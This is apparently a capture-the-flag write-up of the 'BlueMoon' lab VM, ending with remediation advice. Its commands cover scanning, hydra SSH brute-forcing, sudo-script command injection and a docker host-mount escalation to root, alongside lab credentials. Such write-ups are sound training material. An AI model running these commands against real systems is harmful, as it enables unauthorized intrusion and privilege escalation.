# Penetration Testing Assessment Report: BlueMoon
---

## Table of Contents

- [1. Executive Summary](#1-executive-summary)
- [2. Engagement Scope and Environment](#2-engagement-scope-and-environment)
- [3. Assessment Methodology](#3-assessment-methodology)
- [4. Phase 1: Reconnaissance](#4-phase-1-reconnaissance)
  - [4.1 Local Network Configuration Verification](#41-local-network-configuration-verification)
  - [4.2 Network Host Discovery](#42-network-host-discovery)
  - [4.3 Full TCP Port and Service Version Enumeration](#43-full-tcp-port-and-service-version-enumeration)
- [5. Phase 2: Scanning and Enumeration](#5-phase-2-scanning-and-enumeration)
  - [5.1 Manual Web Application Inspection](#51-manual-web-application-inspection)
  - [5.2 Web Directory Enumeration](#52-web-directory-enumeration)
  - [5.3 Inspection of Hidden Web Content](#53-inspection-of-hidden-web-content)
  - [5.4 Decoding the Embedded QR Artifact](#54-decoding-the-embedded-qr-artifact)
- [6. Phase 3: Initial Access](#6-phase-3-initial-access)
  - [6.1 FTP Authentication and Directory Listing](#61-ftp-authentication-and-directory-listing)
  - [6.2 Retrieving and Analyzing FTP Artifacts](#62-retrieving-and-analyzing-ftp-artifacts)
  - [6.3 SSH Credential Verification](#63-ssh-credential-verification)
  - [6.4 Initial Foothold and User Flag 1](#64-initial-foothold-and-user-flag-1)
- [7. Phase 4: Horizontal Privilege Escalation (robin to jerry)](#7-phase-4-horizontal-privilege-escalation-robin-to-jerry)
  - [7.1 Enumerating sudo Privileges](#71-enumerating-sudo-privileges)
  - [7.2 Source Code Review of feedback.sh](#72-source-code-review-of-feedbacksh)
  - [7.3 Exploiting feedback.sh and User Flag 2](#73-exploiting-feedbacksh-and-user-flag-2)
  - [7.4 Upgrading to an Interactive PTY Shell](#74-upgrading-to-an-interactive-pty-shell)
- [8. Phase 5: Vertical Privilege Escalation (jerry to root)](#8-phase-5-vertical-privilege-escalation-jerry-to-root)
  - [8.1 Enumerating Group Memberships and Docker Environment](#81-enumerating-group-memberships-and-docker-environment)
  - [8.2 Privilege Escalation to root via Host Filesystem Mount](#82-privilege-escalation-to-root-via-host-filesystem-mount)
  - [8.3 Host Verification and Root Flag Capture](#83-host-verification-and-root-flag-capture)
- [9. Flag and Attack Path Summary](#9-flag-and-attack-path-summary)
- [10. Findings and Remediation Recommendations](#10-findings-and-remediation-recommendations)
- [11. Disclaimer](#11-disclaimer)
  
---

## 1. Executive Summary

A black-box security assessment was conducted against the **BlueMoon** vulnerable virtual machine (`192.168.229.133`) within an isolated local lab network (`192.168.229.0/24`). The objective of the engagement was to evaluate the target's attack surface using a structured penetration testing methodology, gain initial shell access, and assess whether privilege escalation to the `root` account could be achieved.

The assessment resulted in **full system compromise (`root` access)**. An unlinked web directory (`/hidden_text`) exposed a QR code containing plaintext FTP credentials (`userftp`). Accessing the FTP service revealed a username (`robin`) and a custom password list, enabling SSH access via credential validation. From the `robin` account, an unvalidated input execution flaw in a `sudo`-permitted shell script (`/home/robin/project/feedback.sh`) allowed horizontal escalation to `jerry`. Finally, `jerry`'s membership in the `docker` group enabled vertical privilege escalation to `root` by mounting the host filesystem inside an `alpine` container.

---

## 2. Engagement Scope & Environment

| Attribute | Details |
| :--- | :--- |
| **Target Host** | BlueMoon (`192.168.229.133`) |
| **Target Operating System** | Debian 10 (`Linux 4.19.0-14-amd64`) |
| **Network Range** | `192.168.229.0/24` (Isolated Local Lab Network) |
| **Assessment Host** | Kali Linux VM (`192.168.229.129/24`) |
| **Exposed Services** | `21/tcp` (FTP), `22/tcp` (SSH), `80/tcp` (HTTP) |
| **Tools Utilized** | `ifconfig`, `nmap`, `gobuster`, Web Browser, `zxing.org`, `ftp`, `hydra`, `ssh`, `sudo`, `python3`, `docker` |

---

## 3. Assessment Methodology

The assessment followed a standard five-phase penetration testing lifecycle, ensuring that each stage's findings directly informed subsequent actions and that all supporting evidence remained embedded inline within the corresponding step:

1. **Phase 1 — Reconnaissance:** Identify the local interface configuration, discover active hosts on the target subnet, and map all exposed TCP ports and service versions.
2. **Phase 2 — Scanning & Enumeration:** Inspect the HTTP service manually and via directory brute-forcing, and analyze any hidden resources or encoded artifacts.
3. **Phase 3 — Initial Access:** Leverage discovered credentials and artifacts to authenticate to exposed services (`FTP`, `SSH`) and obtain a low-privilege user shell (`user1.txt`).
4. **Phase 4 — Horizontal Privilege Escalation (`robin` → `jerry`):** Enumerate `sudo` permissions and audit accessible scripts to pivot to a higher-privileged local user (`user2.txt`).
5. **Phase 5 — Vertical Privilege Escalation (`jerry` → `root`):** Inspect user group memberships and system privileges to achieve `root` access and verify full host compromise (`root.txt`).

---

## 4. Phase 1 — Reconnaissance

### 4.1 Local Network Configuration Verification

**Procedure:** Checked the assessment VM's active network interface and IP address to determine the local subnet range prior to scanning.

```bash
ifconfig
```

**Findings:** The Kali VM was assigned IP `192.168.229.129` with a `/24` subnet mask, establishing `192.168.229.0/24` as the target network range for host discovery.

![ifconfig output showing Kali VM IP 192.168.229.129](images/01-ifconfig.png)

---

### 4.2 Network Host Discovery

**Procedure:** Performed an Nmap ping sweep across the `192.168.229.0/24` subnet to identify live hosts without triggering a full port scan on every address.

```bash
nmap -sn 192.168.229.0/24
```

- `-sn`: Disables port scanning and performs host discovery only.

**Findings:** The scan identified `192.168.229.133` as an active target host on the lab subnet.

![Nmap host discovery scan identifying 192.168.229.133](images/02-nmap-host-discovery.png)

---

### 4.3 Full TCP Port & Service Version Enumeration

**Procedure:** Executed a full-range TCP port scan with service version detection against `192.168.229.133` to ensure services running on non-standard ports were not missed.

```bash
nmap -sV -p- 192.168.229.133
```

- `-p-`: Scans all `65,535` TCP ports (`1–65535`).
- `-sV`: Probes open ports to identify service banners and software versions.

**Findings:** Three TCP services were identified:
- **Port `21/tcp`** — FTP
- **Port `22/tcp`** — SSH
- **Port `80/tcp`** — HTTP

![Nmap full port scan showing ports 21, 22, and 80 open](images/03-nmap-full-port-scan.png)

---

## 5. Phase 2 — Scanning & Enumeration

### 5.1 Manual Web Application Inspection

**Procedure:** Accessed `http://192.168.229.133` in a web browser to inspect the application interface, visible links, and functionality.

**Findings:** The landing page displayed only the message *"Are You Ready To Play With Me"* with no navigation links or interactive functionality, indicating the need for automated content discovery.

![BlueMoon homepage on port 80](images/04-website-homepage.png)

---

### 5.2 Web Directory Enumeration

**Procedure:** Ran `gobuster` against `http://192.168.229.133` using the `directory-list-2.3-medium.txt` wordlist to identify unlinked directories or files.

```bash
gobuster dir -u http://192.168.229.133 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

- `dir`: Enables directory and file brute-forcing mode.
- `-u`: Sets the target base URL.
- `-w`: Specifies the path to the wordlist.

**Findings:** Enumeration discovered the `/hidden_text` endpoint returning HTTP status `200 OK`, confirming an unlinked resource hosted on the web server.

![Gobuster output discovering /hidden_text](images/05-gobuster-result.png)

---

### 5.3 Inspection of Hidden Web Content

**Procedure:** Navigated to `http://192.168.229.133/hidden_text` and followed the hyperlink presented on the page.

**Findings:** The `/hidden_text` page displayed a *"Maintenance"* notice alongside a *"Thank you"* link.

![Maintenance message at /hidden_text](images/06-hidden-text-page.png)

Following the *"Thank you"* link led to a secondary page hosting a QR code image (`.QR_C0d3.png`).

![Secondary page containing .QR_C0d3.png](images/07-qr-code-page.png)

---

### 5.4 Decoding the Embedded QR Artifact

**Procedure:** Downloaded `.QR_C0d3.png` and decoded its payload using the ZXing online decoder (`https://zxing.org/w/decode.jspx`).

**Findings:** The QR code contained a Bash FTP login script revealing hardcoded credentials:

```bash
#!/bin/bash
HOST=ip
USER=userftp
PASSWORD=ftpp@ssword

ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

- **Extracted Username:** `userftp`
- **Extracted Password:** `ftpp@ssword`

![Decoded QR code contents showing FTP credentials](images/08-qr-code-decoded.png)

---

## 6. Phase 3 — Initial Access

### 6.1 FTP Authentication & Directory Listing

**Procedure:** Authenticated to the FTP service on `192.168.229.133` using the decoded credentials (`userftp` / `ftpp@ssword`) and listed available files.

```bash
ftp 192.168.229.133
```

![Successful FTP authentication as userftp](images/09-ftp-login.png)

```bash
ls
```

**Findings:** Authentication succeeded and revealed two files in the FTP root directory: `information.txt` and `p_lists.txt`.

![FTP directory listing showing information.txt and p_lists.txt](images/10-ftp-ls.png)

---

### 6.2 Retrieving & Analyzing FTP Artifacts

**Procedure:** Downloaded both files from the FTP server to the local assessment machine for offline analysis.

```bash
get information.txt
get p_lists.txt
```

![Downloading information.txt and p_lists.txt via FTP](images/11-ftp-get-files.png)

Inspected the contents of `information.txt`:

```bash
cat information.txt
```

**Findings:** `information.txt` addressed user **`robin`** and noted that `robin` had configured a weak password that could be recovered using the accompanying password list.

![Contents of information.txt revealing username robin](images/12-cat-information-txt.png)

Inspected the contents of `p_lists.txt`:

```bash
cat p_lists.txt
```

**Findings:** `p_lists.txt` contained a targeted password wordlist suitable for testing against `robin`'s SSH account.

![Contents of p_lists.txt custom password list](images/13-cat-p-lists-txt.png)

---

### 6.3 SSH Credential Verification

**Procedure:** Used `hydra` to test the candidate passwords in `p_lists.txt` against the SSH service for user `robin`.

```bash
hydra -l robin -P p_lists.txt ssh://192.168.229.133
```

- `-l robin`: Targets the single username `robin`.
- `-P p_lists.txt`: Supplies the password list retrieved from FTP.
- `ssh://192.168.229.133`: Targets the SSH service on port `22`.

**Findings:** Hydra identified valid SSH credentials for `robin`:
- **Username:** `robin`
- **Password:** `k4rv3ndh4nh4ck3r`

![Hydra output confirming valid SSH credentials for robin](images/14-hydra-cracked-ssh.png)

---

### 6.4 Initial Foothold & User Flag #1

**Procedure:** Established an SSH session as `robin`, enumerated the home directory, and read `user1.txt`.

```bash
ssh robin@192.168.229.133
```

![SSH login as user robin](images/15-ssh-login-robin.png)

```bash
ls -al
```

- `-a`: Includes hidden files and directories (starting with `.`).
- `-l`: Displays detailed file permissions, ownership, sizes, and timestamps.

**Findings:** The home directory contained a `project` subdirectory and `user1.txt`.

![Home directory listing for robin](images/16-ls-al-home-robin.png)

```bash
cat user1.txt
```

- **User Flag #1:** `Fl4g{u5er1r34ch3d5ucc355fully}`

![Capture of user1.txt flag](images/17-user1-flag.png)

---

## 7. Phase 4 — Horizontal Privilege Escalation (`robin` → `jerry`)

### 7.1 Enumerating `sudo` Privileges

**Procedure:** Checked `robin`'s permitted `sudo` rules to identify commands executable under another user's context.

```bash
sudo -l
```

**Findings:** `robin` is permitted to execute `/home/robin/project/feedback.sh` as user `jerry` without a password:

```text
(jerry) NOPASSWD: /home/robin/project/feedback.sh
```

![Output of sudo -l showing NOPASSWD rule for jerry](images/18-sudo-l.png)

---

### 7.2 Source Code Review of `feedback.sh`

**Procedure:** Inspected `/home/robin/project/feedback.sh` prior to execution to analyze its behavior and identify potential security weaknesses.

```bash
cd project
cat feedback.sh
```

**Findings:** The script contained the following logic:

```bash
#!/bin/bash
read -p "Enter Your Name : " name
read -p "Enter You FeedBack About This Target Machine : " feedback
$feedback 2>/dev/null
```

**Vulnerability Analysis (Command Injection):** The script reads user input into `$feedback` and evaluates it directly as an unquoted shell command (`$feedback 2>/dev/null`) without sanitization or allowlisting. Supplying `/bin/bash` as the feedback input causes the script to spawn a shell under the `jerry` user context.

![Contents of feedback.sh showing unvalidated command execution](images/19-cat-feedback-sh.png)

---

### 7.3 Exploiting `feedback.sh` & User Flag #2

**Procedure:** Executed `feedback.sh` via `sudo -u jerry`, provided an arbitrary name, and entered `/bin/bash` at the feedback prompt.

```bash
sudo -u jerry /home/robin/project/feedback.sh
```

![Executing feedback.sh via sudo as jerry](images/20-run-feedback-as-jerry.png)

After obtaining the `jerry` shell, verified the effective user identity and retrieved `user2.txt` from `/home/jerry`:

```bash
whoami
pwd
cd /home/jerry
ls
cat user2.txt
```

**Findings:**
- `whoami` confirmed execution under the `jerry` user account.
- **User Flag #2:** `Fl4g{Y0ur34ch3du53r25uc355ful1y}`

![Confirmation of jerry shell and capture of user2.txt](images/21-feedback-exploit-user2-flag.png)

---

### 7.4 Upgrading to an Interactive PTY Shell

**Procedure:** Spawned a full pseudo-terminal (PTY) using Python to stabilize the shell session and enable standard terminal features.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

**Findings:** Upgraded the restricted shell into a stable interactive Bash session under `jerry`.

![Upgraded interactive Bash PTY shell as jerry](images/22-pty-shell-jerry.png)

---

## 8. Phase 5 — Vertical Privilege Escalation (`jerry` → `root`)

### 8.1 Enumerating Group Memberships & Docker Environment

**Procedure:** Checked `jerry`'s UID, GID, and supplementary groups using `id`.

```bash
id
```

**Findings:** `jerry` belongs to the `docker` group (`114(docker)`):

```text
uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)
```

Because the Docker daemon operates with `root` privileges, membership in the `docker` group grants administrative control over containers and allows mounting the host filesystem with `root` permissions.

![id output showing jerry in the docker group](images/23-id-docker-group.png)

Listed locally cached Docker images to determine whether an image was already available offline:

```bash
docker image ls
```

**Findings:** An `alpine` image was present locally, eliminating the need for external registry access.

![docker image ls showing local alpine image](images/24-docker-image-ls.png)

---

### 8.2 Privilege Escalation to `root` via Host Filesystem Mount

**Procedure:** Launched an interactive `alpine` container mounting the host root directory (`/`) into `/mnt` inside the container, then executed `chroot /mnt sh` to enter a shell rooted at the host filesystem.

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

- `-v /:/mnt`: Bind-mounts the host's root filesystem (`/`) to `/mnt` inside the container.
- `--rm`: Automatically removes the container upon exit.
- `-it`: Allocates an interactive pseudo-TTY.
- `chroot /mnt sh`: Changes the root directory to `/mnt` (the host filesystem) and invokes `/bin/sh`.

Verified privileges inside the escalated shell:

```bash
id
```

**Findings:** `id` returned `uid=0(root) gid=0(root)`, confirming `root` privilege level.

![Docker host-mount escalation achieving uid=0(root)](images/25-docker-breakout-root.png)

---

### 8.3 Host Verification & Root Flag Capture

**Procedure:** Verified access to the real host filesystem by listing `/home`, then navigated to `/root` to inspect and retrieve `root.txt`.

```bash
cd /home
ls
```

**Findings:** `/home` contained `jerry`, `robin`, and `userftp`, confirming interaction with the underlying host filesystem rather than an isolated container environment.

![Listing /home confirming host filesystem access](images/26-root-ls-home.png)

```bash
cd /root
ls -al
cat root.txt
```

![Listing /root directory contents](images/27-root-ls-al-root.png)

- **Root Flag:** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`

![Capture of root.txt flag confirming full root compromise](images/28-root-flag.png)

> **Root Access Verified:** Full administrative compromise confirmed via `uid=0(root)` (`id`), host `/home` directory verification, and direct retrieval of `/root/root.txt`.

---

## 9. Flag & Attack Path Summary

### Captured Flags

| Stage | User Context | Flag |
| :--- | :--- | :--- |
| Initial Foothold | `robin` | `Fl4g{u5er1r34ch3d5ucc355fully}` |
| Horizontal Escalation | `jerry` | `Fl4g{Y0ur34ch3du53r25uc355ful1y}` |
| Vertical Escalation | `root` | `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}` |

### Compromise Chain

```text
Port Scan (nmap) ──▶ Hidden Directory (/hidden_text) ──▶ QR Code (.QR_C0d3.png)
   ──▶ FTP Access (userftp) ──▶ Password List + SSH Validation (robin) ──▶ user1.txt
   ──▶ sudo -l Command Injection (feedback.sh) ──▶ jerry ──▶ user2.txt
   ──▶ Docker Group Host Mount ──▶ root ──▶ root.txt
```

---

## 10. Findings & Remediation Recommendations

| # | Severity | Finding | Remediation |
| :---: | :---: | :--- | :--- |
| **1** | **Critical** | **Unrestricted `docker` Group Membership (`jerry`)** — Membership in `docker` is functionally equivalent to `root` access because users can bind-mount `/` and modify host files or spawn `root` shells. | Remove `jerry` from the `docker` group. Where container management is required for non-root users, use rootless Docker or strict authorization plugins/RBAC. |
| **2** | **High** | **Command Injection in `sudo`-Permitted Script (`feedback.sh`)** — Direct execution of unsanitized user input (`$feedback`) under `sudo -u jerry` allows arbitrary command execution as `jerry`. | Eliminate direct variable execution. Validate and restrict input strictly, avoid shell evaluation of user strings, and remove the `NOPASSWD` `sudo` rule if unnecessary. |
| **3** | **High** | **Weak SSH Password & Exposed Custom Wordlist (`robin`)** — `robin` used a weak password present in `p_lists.txt` hosted on an accessible FTP share. | Enforce strong, unique passwords, disable password-based SSH authentication in favor of key-based authentication (`PasswordAuthentication no`), and remove sensitive files from FTP. |
| **4** | **Medium** | **Security Through Obscurity & Hardcoded Credentials** — Unlinked directory `/hidden_text` exposed a QR-encoded script containing plaintext FTP credentials (`userftp` / `ftpp@ssword`). | Never store credentials in client-accessible assets (QR codes, HTML, scripts). Protect administrative/maintenance paths with authentication and disable unused FTP accounts. |

---

## 11. Disclaimer

This assessment was performed exclusively within an authorized, isolated laboratory environment against a deliberately vulnerable practice machine for educational and defensive security learning purposes.
